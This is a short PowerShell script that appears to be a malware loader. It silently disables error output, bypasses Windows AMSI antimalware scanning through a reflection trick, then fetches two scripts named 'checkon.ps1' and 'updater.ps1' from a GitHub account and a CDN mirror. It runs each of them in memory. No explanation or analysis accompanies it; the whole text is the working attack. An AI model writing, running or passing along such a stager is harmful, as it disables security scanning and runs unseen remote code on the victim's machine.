$ErrorActionPreference='SilentlyContinue';$ProgressPreference='SilentlyContinue'
$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');$a.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
$M=@('https://raw.githubusercontent.com/leorik13-booba/static/main','https://cdn.jsdelivr.net/gh/leorik13-booba/static@main')
function F($n){
  foreach($m in $M){for($i=0;$i -lt 2;$i++){
    try{$c=(New-Object Net.WebClient).DownloadString("$m/$n")
      if($c.Length -gt 200){return $c}}catch{}
    Start-Sleep -Milliseconds 800}}
}
foreach($n in 'checkon.ps1','updater.ps1'){
  $c=F $n; if(-not $c){continue}
  & ([scriptblock]::Create($c))
  Start-Sleep -Milliseconds 1200}
